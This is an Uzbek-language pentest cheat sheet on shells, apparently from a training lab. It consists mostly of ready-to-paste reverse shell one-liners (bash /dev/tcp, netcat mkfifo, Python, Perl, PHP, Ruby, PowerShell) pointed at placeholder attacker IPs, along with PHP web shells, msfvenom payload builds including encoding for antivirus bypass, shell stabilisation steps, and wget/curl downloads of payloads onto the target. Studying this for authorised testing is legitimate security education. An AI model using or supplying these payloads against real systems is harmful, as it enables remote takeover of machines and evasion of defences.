# 🐚 What the Shell? (Shell nima?)

> **Maqsad:** Reverse shell, bind shell va web shell tushunchalarini o'rganish va amalda qo'llash.

---

## 📖 Shell nima?

**Shell** — tizim bilan buyruqlar orqali muloqot qilish imkonini beruvchi interfeys. Pentest da shell = maqsad tizimda buyruq ishlatish imkoniyati.

---

## 🔄 Shell Turlari

### 1. Reverse Shell (Teskari Shell) — Eng Ko'p Ishlatiladigan
```
Maqsad → Hujumchi (Hujumchi portda kutadi)

# Hujumchi tomonda:
nc -lvnp 4444

# Maqsad tizimda (RCE orqali):
bash -i >& /dev/tcp/HUJUMCHI_IP/4444 0>&1
```

**Afzalligi:** Firewall ko'pincha chiquvchi trafikni bloklaydi, shuning uchun maqsad tizimdan chiquvchi ulanish ko'proq ishlaydi.

### 2. Bind Shell
```
Hujumchi → Maqsad (Maqsad portda kutadi)

# Maqsad tizimda:
nc -lvnp 4444 -e /bin/bash

# Hujumchi tomonda:
nc 10.10.10.1 4444
```

### 3. Web Shell
```php
# PHP web shell:
<?php system($_GET['cmd']); ?>
<?php echo shell_exec($_GET['cmd']); ?>

# Ishlatish:
http://target.com/shell.php?cmd=id
http://target.com/shell.php?cmd=whoami
```

---

## 🔧 Netcat (nc) bilan Shell

```bash
# Tinglovchi (Listener):
nc -lvnp 4444
# -l = listen
# -v = verbose
# -n = DNS hal qilmasdan
# -p = port

# Bind shell (Linux):
nc -lvnp 4444 -e /bin/bash

# Bind shell (Windows):
nc -lvnp 4444 -e cmd.exe

# Netcat versiyasini tekshirish:
nc -h    # -e bo'lsa traditional, bo'lmasa OpenBSD
```

---

## 🐧 Linux Reverse Shell Payloadlari

```bash
# Bash:
bash -i >& /dev/tcp/IP/PORT 0>&1
bash -c 'bash -i >& /dev/tcp/IP/PORT 0>&1'

# Netcat (traditional):
nc IP PORT -e /bin/bash

# Netcat (OpenBSD — -e yo'q):
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc IP PORT > /tmp/f

# Python 3:
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])'

# Python 2:
python -c 'import socket,subprocess,os;s=socket.socket();s.connect(("IP",PORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# Perl:
perl -e 'use Socket;$i="IP";$p=PORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/bash -i");'

# PHP:
php -r '$sock=fsockopen("IP",PORT);exec("/bin/bash -i <&3 >&3 2>&3");'

# Ruby:
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("IP","PORT");while(cmd=c.gets);IO.popen(cmd,"r"){|io|c.print io.read}end'
```

---

## 🪟 Windows Reverse Shell Payloadlari

```powershell
# PowerShell:
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('IP',PORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"

# CMD (netcat o'rnatilgan bo'lsa):
nc.exe IP PORT -e cmd.exe
```

---

## 🔨 msfvenom — Payload Yaratish

```bash
# Linux reverse shell (ELF):
msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf

# Linux meterpreter:
msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f elf > shell.elf

# Windows reverse shell (EXE):
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=PORT -f exe > shell.exe

# Windows meterpreter:
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=PORT -f exe > shell.exe

# PHP web shell:
msfvenom -p php/reverse_php LHOST=IP LPORT=PORT -f raw > shell.php

# ASP (Windows IIS):
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=PORT -f asp > shell.asp

# JSP (Java):
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=PORT -f raw > shell.jsp

# Barcha formatlar:
msfvenom --list formats

# Encoder bilan (antivirus bypass):
msfvenom -p windows/shell_reverse_tcp LHOST=IP LPORT=PORT \
  -e x86/shikata_ga_nai -i 3 -f exe > encoded_shell.exe
```

---

## 🖥️ Shell Stabilizatsiya (Barqarorlashtirish)

Raw netcat shell noqulay — Ctrl+C ni bosish mumkin emas, tab completion yo'q.

### Usul 1: Python pty
```bash
# 1. Tizimda:
python3 -c 'import pty; pty.spawn("/bin/bash")'

# 2. Ctrl+Z (background ga)

# 3. Hujumchi terminalda:
stty raw -echo; fg

# 4. Tizimda:
export TERM=xterm
reset
```

### Usul 2: rlwrap
```bash
# Hujumchida tinglovchi:
rlwrap nc -lvnp 4444
# Avtomatik to'liq shell imkoniyatlari!
```

### Usul 3: socat
```bash
# Hujumchida:
socat file:`tty`,raw,echo=0 tcp-listen:4444

# Maqsadda:
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:IP:4444
```

---

## 🌐 Fayl Uzatish (Shell dan)

```bash
# HTTP server (hujumchida):
python3 -m http.server 8000

# Maqsad tizimda yuklab olish:
wget http://IP:8000/shell.elf
curl http://IP:8000/shell.elf -o shell.elf

# Netcat bilan:
# Hujumchi (yuboruvchi):
nc -lvnp 9999 < fayl.txt
# Maqsad (qabul qiluvchi):
nc IP 9999 > fayl.txt
```

---

## 💡 Eslab Qolish Uchun

| Shell turi | Qachon | Buyruq |
|-----------|--------|--------|
| **Reverse** | Har doim (firewall bypass) | Maqsad → Hujumchi |
| **Bind** | Firewall yo'q | Hujumchi → Maqsad |
| **Web** | Web server RCE | `?cmd=id` |

```bash
# Tezkor tinglovchi:
nc -lvnp 4444

# Tezkor reverse shell:
bash -i >& /dev/tcp/IP/4444 0>&1

# Shell stabilizatsiya:
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z → stty raw -echo; fg → export TERM=xterm

# Payload yaratish:
msfvenom -p linux/x86/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf > shell.elf
```

**Foydali sayt:** https://revshells.com — barcha reverse shell payloadlari bir joyda!
